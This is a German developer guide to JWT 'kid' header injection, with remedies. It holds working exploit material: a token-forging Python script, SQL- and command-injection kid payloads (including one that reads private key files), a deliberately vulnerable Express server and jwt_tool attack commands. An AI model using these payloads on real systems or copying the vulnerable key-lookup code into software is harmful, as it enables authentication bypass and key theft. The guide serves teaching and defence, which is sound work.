---
title: JWT-Header-Parameter-Injektion „kid"
description: Ein Entwicklerleitfaden zur Schwachstelle der JWT-kid-Header-Parameter-Injektion – wie angreiferkontrollierte Schlüssel-IDs Path Traversal, SQL-Injection, Command Injection und Algorithmenverwechslung ermöglichen, um gültige Token zu fälschen, plus Erkennung und Gegenmaßnahmen.
created: 2026-08-09
tags:
  - security
  - jwt
  - injection
  - authentication
  - web-security
  - cryptography
status: stable
---

# JWT-Header-Parameter-Injektion „kid"

Ein JSON Web Token (JWT) ist ein base64url-kodierter, signierter Behälter mit drei Teilen: einem **Header**, einem **Payload** und einer **Signatur**. Der Header trägt Metadaten über das Token – am wichtigsten den Signieralgorithmus (`alg`) und optional eine **Key ID** (`kid`). Der `kid`-Parameter soll dem Prüfer mitteilen, *welcher* Schlüssel aus einer Gruppe von Schlüsseln zur Überprüfung der Signatur verwendet werden soll.

Das `kid`-Feld funktioniert nur, weil der Server ihm **als Hinweis für die Schlüsselsuche vertraut**. Wenn eine Anwendung ein vom Angreifer kontrolliertes `kid` direkt in einen Dateisystempfad, eine SQL-Abfrage oder einen Shell-Befehl einsetzt, um den Verifikationsschlüssel zu beschaffen, kann der Angreifer den Server dazu bringen, vom Angreifer gewähltes Schlüsselmaterial zu verwenden – und anschließend Token fälschen, die die Verifikation bestehen.

Diese Seite erklärt die Schwachstelle, zeigt echten Exploit-Code und nennt konkrete Fixes.

---

## Auf einen Blick

| Attribut | Detail |
|---|---|
| **Grundursache** | Nicht validierter `kid`-Headerwert, der zum Auflösen oder Abrufen des Verifikationsschlüssels verwendet wird |
| **Auswirkung** | Vollständiger Authentifizierungs-Bypass, Privilegieneskalation, Schlüsseloffenlegung, Remote Code Execution (via Command Injection) |
| **Wichtigste CWEs** | [CWE-347](https://cwe.mitre.org/data/definitions/347.html) Unsachgemäße Überprüfung der kryptografischen Signatur, [CWE-73](https://cwe.mitre.org/data/definitions/73.html) Path Traversal, [CWE-89](https://cwe.mitre.org/data/definitions/89.html) SQL Injection, [CWE-78](https://cwe.mitre.org/data/definitions/78.html) OS Command Injection |
| **Schweregrad** | Hoch bis kritisch |
| **Wo der Bug steckt** | Anwendungs-Glue-Code, der Schlüssel auflöst – die JWT-Bibliothek selbst löst `kid` für Sie normalerweise nicht auf |
| **Erste breite Dokumentation** | Etwa 2015–2016 zusammen mit der `alg`-Verwechslungsforschung (z. B. Tim McLeans „Critical vulnerabilities in JSON Web Token libraries") |

---

## Was `kid` ist und warum es gefährlich ist

In [RFC 7515 (§4.1.4)](https://www.rfc-editor.org/rfc/rfc7515#section-4.1.4) ist `kid` ein „Hinweis", der angibt, welcher Schlüssel zum Schützen des JWS verwendet wurde. Ein typischer Header sieht so aus:

```json
{
  "alg": "HS256",
  "typ": "JWT",
  "kid": "key-2025-01"
}
```

Das Token wird als drei durch Punkte getrennte base64url-Segmente übertragen:

```
 ┌───────────── Header ──────────────┐ ┌────────── Payload ──────────┐ ┌───── Signature ─────┐
 │ {                                 │ │ {                           │ │                     │
 │   "alg": "HS256",                 │ │   "sub":  "admin",          │ │ HMAC-SHA256(        │
 │   "typ": "JWT",                   │ │   "role": "admin",          │ │   header.payload,   │
 │   "kid": "<attacker-controlled>"  │ │   "iat":  1754697600        │ │   <resolved key>    │
 │ }                                 │ │ }                           │ │ )                   │
 └───────────────────────────────────┘ └─────────────────────────────┘ └─────────────────────┘
 eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCIsImtpZCI6Ii4uLy4uLy4uL2Rldi9udWxsIn0.eyJzdWIiOiJhZG1pbiJ9.4t2s9...
```

Zwei Tatsachen machen das für Angreifer interessant:

1. **Der Header ist von niemandem signiert.** Der Header wird *vor* der Signaturprüfung gelesen, sodass der Angreifer `kid` auf eine beliebige Zeichenfolge setzen kann – Pfadtrenner, Leerzeichen, einfache Anführungszeichen, Shell-Metazeichen. Die Base64url-Kodierung schränkt den dekodierten JSON-Inhalt überhaupt nicht ein.
2. **Der Server handelt nach `kid`, bevor er weiß, ob das Token legitim ist.** Die Schlüsselsuche erfolgt zuerst; die Verifikation danach.

Der Bug liegt nicht in JWT-Bibliotheken. Bibliotheken wie `jsonwebtoken` (Node.js), `PyJWT` und `jjwt` erwarten, dass *Sie* den richtigen Schlüssel bereitstellen. Die Schwachstelle tritt in dem Code auf, der `kid` einem Schlüssel zuordnet.

---

## Warum das wichtig ist

- **Vollständiger Authentifizierungs-Bypass.** Ein Angreifer legt ein selbstsigniertes Token vor, das der Server als gültige Sitzung für `admin`, `root` oder eine andere Identität akzeptiert.
- **Keine Benutzerinteraktion erforderlich.** Der Angriff erfolgt vollständig offline, sobald der Angreifer weiß (oder erraten kann), wie Schlüssel aufgelöst werden.
- **Offenlegung von Schlüsselmaterial.** Path Traversal und Command Injection können private Schlüssel (`/etc/ssl/private/...`, Anwendungsgeheimnisse) vom Server lesen.
- **Kombinierbar mit `alg`-Verwechslung.** Selbst ein Server, der asymmetrische RSA-Schlüssel verwendet, kann auf symmetrisches HMAC herabgestuft werden, wobei der *öffentliche* Schlüssel als HMAC-Geheimnis verwendet wird.
- **Unsichtbar in Logs.** Fehlgeschlagene und erfolgreiche Verifikationen sehen wie normaler Datenverkehr aus; es gibt keinen zweiten Faktor oder keine Anomalie, es sei denn, Sie fügen eine hinzu.

---

## Anatomie des Angriffs

Der Angriff folgt immer dem gleichen Muster:

```
 Attacker
   │
   │ 1. Forge JWT: set a malicious kid and an HS256 (or downgraded) alg,
   │    then sign with the key material the server will derive.
   ▼
┌───────────────────────────────┐
│ Header                        │
│ {                             │
│   "alg": "HS256",             │
│   "kid": "../../../../dev/    │
│           null"               │   ← path traversal
│ }                             │
└───────────────────────────────┘
   │
   │ 2. Server resolves verification key using kid
   ▼
┌───────────────────────────────┐
│ Key resolution                │
│ fs.readFileSync("keys/" +     │
│                kid)           │
│   → reads /dev/null (empty)   │
└───────────────────────────────┘
   │
   │ 3. Signature checked with derived key
   ▼
┌───────────────────────────────┐
│ HMAC-SHA256(token, "")  ✓     │
└───────────────────────────────┘
   │
   │ 4. Token accepted → authenticated as admin
   ▼
 Authentication bypass
```

Konkret führt der Angreifer folgende Schritte aus:

1. Ein *beliebiges* Token vom Ziel erlangen (oder einfach das öffentliche JWT-Format dekodieren – das Header-Format ist dokumentiert).
2. Einen neuen Header mit einem bösartigen `kid` und üblicherweise `"alg": "HS256"` erstellen.
3. Das Token mit dem Geheimnis signieren, das der Server ableiten wird:
   - der leeren Zeichenfolge, wenn `kid` auf `/dev/null` zeigt,
   - den Bytes einer öffentlichen Schlüsseldatei bei Ausnutzung der `alg`-Verwechslung,
   - einer vom Angreifer gewählten Zeichenfolge, wenn `kid` ein `UNION SELECT` in SQL injiziert,
   - der Ausgabe eines Shell-Befehls, wenn der Server `kid` ausführt.
4. Das Token senden. Der Server löst den Schlüssel anhand des bösartigen `kid` auf, prüft die Signatur gegen den abgeleiteten Schlüssel und akzeptiert das Token.

---

## Angriffsvarianten

### 1. Path Traversal → Fälschung mit leerem Schlüssel (`/dev/null`)

Die bekannteste Variante. Der Server baut aus `kid` einen Dateisystempfad:

```javascript
// VULNERABLE: kid is concatenated into a filesystem path.
const fs = require('fs');
const KEY_DIR = '/opt/app/keys';

function resolveKey(kid) {
  return fs.readFileSync(KEY_DIR + '/' + kid);
}
```

Ein Angreifer sendet:

```
kid = "../../../../../../dev/null"
```

Der Server löst `/opt/app/keys/../../../../../../dev/null` → `/dev/null` auf, liest eine **leere Datei** und verwendet ein **leeres HMAC-Geheimnis**, um die Signatur zu prüfen. Das Signieren mit einem leeren Schlüssel ist trivial:

```python
#!/usr/bin/env python3
"""Forge a JWT for the /dev/null empty-key attack."""
import base64
import hashlib
import hmac
import json


def b64url(data: bytes) -> bytes:
    return base64.urlsafe_b64encode(data).rstrip(b"=")


def forge(kid: str, claims: dict, secret: bytes) -> str:
    header = {"alg": "HS256", "typ": "JWT", "kid": kid}
    signing_input = (
        b64url(json.dumps(header).encode())
        + b"."
        + b64url(json.dumps(claims).encode())
    )
    sig = b64url(hmac.new(secret, signing_input, hashlib.sha256).digest())
    return (signing_input + b"." + sig).decode()


if __name__ == "__main__":
    token = forge(
        kid="../../../../../../dev/null",
        claims={"sub": "admin", "role": "admin", "iat": 1754697600},
        secret=b"",  # /dev/null is empty; HMAC with an empty key
    )
    print(token)
```

Hinweise:

- `path.join()` / `path.resolve()` **helfen nicht**, wenn der Basispfad absolut ist. Die Normalisierung kollabiert `..`-Segmente bis zum Dateisystem-Root, sodass `path.join('/opt/app/keys', '../../../../dev/null')` immer noch `/dev/null` erreicht. Nur eine explizite Containment-Prüfung behebt das.
- Jeder *bekannte* Dateiinhalt kann auf dieselbe Weise verwendet werden, nicht nur eine leere Datei. Wenn der Angreifer Dateibytes vorhersagen oder erlangen kann, werden diese Bytes zum HMAC-Geheimnis. PEM-Dateien sind ein häufiges Ziel, da sie öffentlich sind.

### 2. SQL Injection → vom Angreifer gewähltes Geheimnis

Manche Anwendungen speichern Schlüsselmaterial in einer Datenbank und schlagen es über `kid` nach:

```python
# VULNERABLE: kid is interpolated into a SQL statement.
import sqlite3

DB = "keys.db"

def resolve_key(kid):
    conn = sqlite3.connect(DB)
    cur = conn.cursor()
    cur.execute(f"SELECT key_material FROM keys WHERE kid = '{kid}'")
    row = cur.fetchone()
    conn.close()
    return row[0] if row else None
```

Ein Angreifer sendet:

```
kid = "' UNION SELECT 'attacker-supplied-secret' -- "
```

Der Server führt aus:

```sql
SELECT key_material FROM keys WHERE kid = '' UNION SELECT 'attacker-supplied-secret' -- '
```

Die Abfrage liefert das Literal des Angreifers als Schlüsselmaterial zurück, und der Angreifer signiert damit:

```python
import jwt

token = jwt.encode(
    {"sub": "admin", "role": "admin"},
    "attacker-supplied-secret",          # returned by the injected UNION SELECT
    algorithm="HS256",
    headers={"kid": "' UNION SELECT 'attacker-supplied-secret' -- "},
)
```

Hinweise:

- Die genaue Anführungszeichen- und Kommentarsyntax variiert je nach Datenbank (`-- ` funktioniert in SQLite, PostgreSQL, MySQL; `/*` funktioniert auch in MySQL). Testen Sie gegen den Dialekt des Ziels.
- Der Fix ist derselbe wie bei jeder SQL-Injection: parametrisierte Abfragen, niemals String-Interpolation.

### 3. Command Injection → RCE / Beliebiges Lesen von Dateien

Wenn der Server zur Schlüsseldatei-Beschaffung eine Shell aufruft:

```javascript
// VULNERABLE: kid is interpolated into a shell command.
const { execSync } = require('child_process');

function resolveKey(kid) {
  const output = execSync(`cat /opt/app/keys/${kid}`).toString();
  return output.trim();
}
```

Ein Angreifer kann den Pfad verlassen und beliebige Befehle ausführen:

```
kid = "; whoami #"
```

Der Server führt aus:

```sh
cat /opt/app/keys/; whoami #
```

`cat` schlägt auf dem gefälschten Pfad fehl, `whoami` gibt etwas aus, und der Angreifer erhält eine Befehlsausführungs-Primitive. Noch besser: Ein Angreifer kann das private Schlüsselmaterial des Servers lesen:

```
kid = "; cat /etc/ssl/private/keys.db #"
```

Hinweise:

- Command Injection wird hier gewöhnlich für **Remote Code Execution** oder **Dateioffenlegung** demonstriert; es ist eine stärkere Primitive als die alleinige Signaturfälschung.
- Shell-Metazeichen überstehen die Base64url-Kodierung, sodass `;`, `$`, `` ` ``, `&`, `|` und `#` im dekodierten Header unversehrt ankommen.

### 4. Algorithmenverwechslung (`kid` + `alg`)

Der `kid`-Angriff verbindet sich oft mit der klassischen **Algorithmenverwechslungs**-Schwäche: Der Server verifiziert normalerweise mit einem RSA-öffentlichen Schlüssel, aber der Verifikationsaufruf erlaubt fälschlicherweise `HS256`. Der Angreifer setzt `kid` auf den Namen einer *öffentlichen* Schlüsseldatei und signiert mit den *Bytes* des öffentlichen Schlüssels als HMAC-Geheimnis.

```javascript
// VULNERABLE: asymmetric key file loaded into a symmetric algorithm.
const jwt = require('jsonwebtoken');
const fs = require('fs');

function verifyToken(token) {
  const { header } = jwt.decode(token, { complete: true });
  // Public key file selected by kid...
  const key = fs.readFileSync('/opt/app/keys/' + header.kid + '.pem');
  // ...and HS256 is allowed alongside RS256 — the confusion.
  return jwt.verify(token, key, { algorithms: ['RS256', 'HS256'] });
}
```

Angriff:

```python
import jwt

# RSA public keys are, by design, public. The attacker can read them.
public_key = open("public.pem", "rb").read()

token = jwt.encode(
    {"sub": "admin", "role": "admin"},
    public_key,               # public key bytes used as an HMAC secret
    algorithm="HS256",
    headers={"kid": "public"},  # resolves to public.pem on the server
)
```

Der Server lädt `public.pem`, interpretiert seine PEM-Bytes als HMAC-Geheimnis und verifiziert – weil `HS256` in der Liste der erlaubten Algorithmen steht – das Token des Angreifers. Genau diese Fehlerklasse wurde 2015 von Tim McLean dokumentiert und in mehreren populären JWT-Bibliotheken gefunden.

---

## Ein vollständiger verwundbarer Server (Path Traversal)

Um den Angriff lokal zu reproduzieren, hier der minimale kaputte Verifizierer:

```javascript
// server.js — DO NOT USE. Deliberately vulnerable JWT verifier.
const express = require('express');
const fs = require('fs');
const path = require('path');
const jwt = require('jsonwebtoken');

const app = express();
app.use(express.json());

const KEY_DIR = path.join(__dirname, 'keys');

function resolveKey(kid) {
  // VULNERABLE: kid is concatenated into a filesystem path.
  return fs.readFileSync(KEY_DIR + '/' + kid);
}

app.post('/api/session', (req, res) => {
  const token = req.body.token;
  const header = jwt.decode(token, { complete: true }).header;

  try {
    const secret = resolveKey(header.kid);
    const payload = jwt.verify(token, secret, { algorithms: ['HS256'] });
    res.json({ ok: true, user: payload.sub, role: payload.role });
  } catch (err) {
    res.status(401).json({ ok: false, error: 'invalid token' });
  }
});

app.listen(3000);
```

So nutzen Sie ihn aus:

```bash
# 1. Start the server with a keys/ directory containing some key file.
mkdir -p keys && echo "legacy-secret" > keys/legacy.pem
node server.js &

# 2. Capture any existing token (or craft a dummy one), then tamper:
python3 jwt_tool.py "$JWT" -I -hc kid -hv "../../../../../../dev/null" -S hs256 -p ""

# 3. Present the forged token:
curl -X POST http://localhost:3000/api/session \
  -H 'Content-Type: application/json' \
  -d '{"token":"<forged-jwt>"}'
```

Wenn `keys/` neben dem Server liegt, klettert der Pfad `keys/../../../../../../dev/null` aus dem Projektverzeichnis hinaus und landet auf `/dev/null`. Der Server liest null Bytes, und die HMAC-Signatur mit leerer Zeichenfolge stimmt überein.

---

## Erkennen und Testen

### Manuelles Testen

1. Dekodieren Sie ein Token und prüfen Sie den Header: Übernimmt oder akzeptiert der Server ein beliebiges `kid`?
2. Senden Sie ein Token mit jedem dieser `kid`-Werte und beobachten Sie das Verhalten:
   - `../../../../../../etc/passwd` — Path Traversal (achten Sie auf Timing, Fehler oder eine Änderung des Verifikationsergebnisses),
   - `' UNION SELECT 'pwned' -- ` — SQL Injection (signieren Sie mit `pwned`),
   - `; sleep 5 #` — Command Injection (achten Sie auf eine Verzögerung von 5 Sekunden),
   - einen bekannten öffentlichen Schlüsseldateinamen in Kombination mit `alg: HS256` — Algorithmenverwechslung.
3. Eine 200-Antwort mit vom Angreifer gewählten Claims bestätigt den Bypass.

### Werkzeuge

**jwt_tool** — Umgebung: Python 3.x / CLI. Es automatisiert Header-Manipulation und erneutes Signieren:

```bash
git clone https://github.com/ticarpi/jwt_tool
cd jwt_tool
python3 -m pip install -r requirements.txt
python3 jwt_tool.py "$JWT" -I -hc kid -hv "../../../../../../dev/null" -S hs256 -p ""
```

Weitere Optionen: die **JWT Editor**-Erweiterung von Burp Suite und das Lab **JWT authentication bypass via `kid` header path traversal** von PortSwigger in der Web Security Academy.

### Statische Analyse

Durchsuchen Sie die Codebasis nach `kid`, das in gefährliche Senken fließt:

```bash
grep -RniE --include='*.js' --include='*.py' --include='*.java' 'kid' . \
  | grep -iE 'readfile|createquer|execute|exec|spawn|query'
```

Jeder Treffer, bei dem `kid` in einen Pfad, eine SQL-Zeichenfolge oder einen Shell-Befehl konkateniert wird, ist ein Befund. Beachten Sie, dass `path.join` und `path.resolve` *nicht* automatisch sicher sind, wenn der Basispfad absolut ist.

---

## Fixes und Gegenmaßnahmen

### 1. Registry / Allowlist (bevorzugt)

Lösen Sie Schlüssel niemals dynamisch aus Angreifereingaben auf. Pflegen Sie eine explizite Zuordnung von `kid` → Schlüsselobjekt, wobei `kid` eine undurchsichtige, vom Server gewählte Kennung ist:

```javascript
const jwt = require('jsonwebtoken');
const fs = require('fs');

// The ONLY place keys are resolved from.
// kid values are opaque strings chosen by the server, not by the client.
const keyRegistry = new Map([
  ['key-2025-01', { alg: 'RS256', key: fs.readFileSync('/secrets/keys/key-2025-01.pem') }],
  ['key-2025-02', { alg: 'RS256', key: fs.readFileSync('/secrets/keys/key-2025-02.pem') }],
]);

function verifyToken(token) {
  const { header } = jwt.decode(token, { complete: true });

  const entry = keyRegistry.get(header.kid);
  if (!entry) {
    throw new Error('Unknown key id');
  }
  if (entry.alg !== header.alg) {
    throw new Error('Algorithm mismatch for key id');
  }

  return jwt.verify(token, entry.key, { algorithms: [entry.alg] });
}
```

Die Map ist der Vertrag: unbekanntes `kid` → ablehnen. Dateisystem, SQL oder Shell sind nie involviert.

### 2. Parametrisierte Abfragen (falls eine Datenbank unvermeidbar ist)

Wenn Sie Schlüsselmaterial tatsächlich in einer Datenbank speichern müssen, verwenden Sie mindestens parametrisierte Abfragen:

```python
import sqlite3

def resolve_key(kid):
    conn = sqlite3.connect("keys.db")
    cur = conn.cursor()
    # SAFE: kid is bound as data, never parsed as SQL syntax.
    cur.execute("SELECT key_material FROM keys WHERE kid = ?", (kid,))
    row = cur.fetchone()
    conn.close()
    return row[0] if row else None
```

Parametrisierung behebt die Injektion, aber **nicht** das Vertrauensproblem: Ein Angreifer kann weiterhin gültige IDs enumerieren. Kombinieren Sie sie mit dem Registry-Muster – speichern Sie nur vom Server ausgegebene undurchsichtige IDs und behandeln Sie jede unbekannte ID als Fehler.

### 3. Eingabevalidierung als Defense in Depth

Validieren Sie `kid` *vor* jeder Suche, selbst mit einer Allowlist:

```python
import re

KID_RE = re.compile(r"^[a-zA-Z0-9-]{1,64}$")

def resolve_key(kid):
    if not KID_RE.fullmatch(kid or ""):
        raise ValueError("invalid kid")
    # ...lookup in registry / parameterized query...
```

Formvalidierung allein ist kein vollständiger Fix (eine UUID im gültigen Format kann immer noch eine sensible Zeile benennen), aber sie eliminiert die Path-Traversal- und Command-Injection-Varianten vollständig und ist günstig hinzuzufügen.

### 4. Algorithmen-Pinning

- Speichern Sie den erwarteten Algorithmus zusammen mit jedem Schlüssel und lehnen Sie Abweichungen ab (siehe Registry-Beispiel oben).
- Nehmen Sie `HS256` niemals in die erlaubte Liste für einen Verifizierer mit asymmetrischen Schlüsseln auf. Das `algorithms`-Array ist ein Sicherheitskontrollmittel, kein Komfortfeature.
- Lehnen Sie Mehrdeutigkeit ab: Wenn ein Schlüsseleintrag `RS256` angibt, muss ein Token, das für dieses `kid` `alg: HS256` behauptet, fehlschlagen.

### 5. Sicherere Schlüsselverteilung (JWKS)

Wenn Sie Schlüsselrotation ohne Redeployments benötigen, stellen Sie Schlüssel über einen JWKS-Endpunkt bereit und rufen Sie sie mit einem gehärteten Client ab:

```javascript
const jwksClient = require('jwks-rsa');

const client = jwksClient({
  jwksUri: 'https://auth.example.com/.well-known/jwks.json', // hardcoded, trusted
});

function getKey(header, callback) {
  // client does NOT accept an arbitrary URL from the token header.
  client.getSigningKey(header.kid, (err, key) => {
    callback(err, key.getPublicKey());
  });
}

jwt.verify(token, getKey, { algorithms: ['RS256'] });
```

Hinterlegen Sie die `jwksUri` fest im Code; vertrauen Sie niemals dem `jku`-Header; verwenden Sie TLS; und pinnen Sie `algorithms: ['RS256']` (oder Ihre vorgesehene asymmetrische Menge).

### 6. Den vollständigen Claim-Satz verifizieren

Die Schlüsselbehandlung ist nur die halbe JWT-Sicherheit. Validieren Sie nach der Signaturprüfung immer `exp`, `nbf`, `iss` und `aud`, und nutzen Sie die eingebaute Validierung der Bibliothek, anstatt Prüfungen selbst zu stricken.

---

## Abwägungen

| Ansatz | Sicherheit | Betrieblicher Aufwand | Anmerkungen |
|---|---|---|---|
| Statische Registry / Allowlist | Am besten | Niedrig | Manueller Schritt bei der Schlüsselrotation; die `kid`-Menge wird mit der App versioniert |
| DB-gestützte Suche (parametrisiert) | Gut | Mittel | Fügt dem Authentifizierungspfad eine Datenbankabhängigkeit hinzu; benötigt weiterhin undurchsichtige, vom Server ausgegebene IDs |
| Nur Formvalidierung | Allein schwach | Niedrig | Stoppt Path-/Command-Varianten; stoppt keine SQLi oder ID-Enumeration |
| JWKS-Endpunkt | Mittel–Gut | Mittel–Hoch | Ermöglicht Rotation ohne Redeployments; achten Sie auf `jku`/SSRF-Angriffsfläche, Caching und Algorithmen-Pinning |
| Shared-Secret-HMAC (HS*) | Schlecht für mehrere Parteien | Niedrig | Jeder Inhaber des Geheimnisses kann Token prägen; bevorzugen Sie asymmetrische Algorithmen |

Der Registry-Ansatz kostet bei der Rotation eine Deploy-Konfigurationsänderung. Der pragmatische Kompromiss für die meisten Systeme: **eine Allowlist von `kid`-Werten**, die in der Konfiguration gespeichert ist, jeweils zugeordnet zu einer Schlüsselreferenz – sodass `kid` niemals einen Dateisystempfad, eine SQL-Anweisung oder einen Shell-Befehl berührt.

---

## Best-Practices-Checkliste

- [ ] Behandeln Sie den **gesamten JWT-Header** als nicht vertrauenswürdige Eingabe – einschließlich `kid`, `jku`, `jwk`, `x5u`, `x5c`.
- [ ] Fügen Sie `kid` niemals in einen Dateisystempfad, eine SQL-Zeichenfolge, einen Shell-Befehl oder eine URL ein.
- [ ] Lösen Sie Schlüssel nur über eine serverseitige Registry auf, die mit undurchsichtigen, vom Server ausgegebenen IDs schlüsselt.
- [ ] Lehnen Sie unbekannte `kid`-Werte ab, anstatt auf einen Standardschlüssel zurückzufallen.
- [ ] Validieren Sie das `kid`-Format (z. B. UUID oder `^[A-Za-z0-9-]{1,64}$`) als Defense in Depth.
- [ ] Pinnen Sie den Algorithmus pro Schlüssel; erlauben Sie niemals symmetrische Algorithmen für asymmetrische Schlüssel.
- [ ] Validieren Sie `exp`, `nbf`, `iss` und `aud` nach der Signaturprüfung.
- [ ] Verwenden Sie asymmetrische Algorithmen (`RS256`, `ES256`, `EdDSA`) für alles, an dem mehrere Parteien beteiligt sind; halten Sie HMAC-Geheimnisse mit hoher Entropie und rotieren Sie sie, wenn HS* wirklich erforderlich ist.
- [ ] Fügen Sie Monitoring für wiederholte Verifikationsfehler und unerwartete `kid`-Werte hinzu.

---

## Verwandte Header-Parameter-Angriffe

`kid` ist nicht der einzige Header-Parameter, der als Waffe eingesetzt werden kann:

| Header | Angriff | Anmerkungen |
|---|---|---|
| `kid` | Path Traversal, SQLi, Command Injection, Algorithmenverwechslung | Auf dieser Seite behandelt |
| `jku` | SSRF / Abrufen von angreifergehostetem JWKS | URL gegen eine Allowlist prüfen; niemals beliebige URLs abrufen |
| `jwk` | Eingebetteter Angreiferschlüssel | In-Token-Schlüssel ablehnen, es sei denn, die Anwendung benötigt sie wirklich |
| `x5u` / `x5c` | Vom Angreifer gelieferte X.509-Kette / SSRF | CAs pinnen und die Zertifikatskette gegen eine vertrauenswürdige Root validieren |
| `alg` | Algorithmenverwechslung / `none` | Immer eine explizite `algorithms`-Allowlist übergeben |

---

## Referenzen

- RFC 7515 — JSON Web Signature (JWS): [`kid`-Definition](https://www.rfc-editor.org/rfc/rfc7515#section-4.1.4)
- Tim McLean, [Critical vulnerabilities in JSON Web Token libraries](https://auth0.com/blog/critical-vulnerabilities-in-json-web-token-libraries/) (2015)
- OWASP, [JSON Web Token Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/JSON_Web_Token_for_Java_Cheat_Sheet.html)
- PortSwigger Web Security Academy, [JWT attacks](https://portswigger.net/web-security/jwt) – enthält das `kid`-Path-Traversal-Lab
- ticarpi, [jwt_tool](https://github.com/ticarpi/jwt_tool) – JWT-Testtoolkit

---

## Zusammenfassung

JWT-`kid`-Header-Parameter-Injektion ist ein schwerwiegender Authentifizierungsfehler, der durch Code verursacht wird, der ein vom Angreifer kontrolliertes Header-Feld als vertrauenswürdige Schlüsselauswahl-Primitive behandelt. Was auch immer es füttert – einen Dateisystempfad, eine SQL-WHERE-Klausel, einen Shell-Befehl oder eine Algorithmusentscheidung – wird zu einer Fälschungs-Primitive. Der Fix ist einfach zu formulieren und günstig umzusetzen: **Halten Sie `kid` vollständig aus Pfaden, Anweisungen und Befehlen heraus und lösen Sie Schlüssel nur über eine serverseitige Registry mit gepinnten Algorithmen auf.**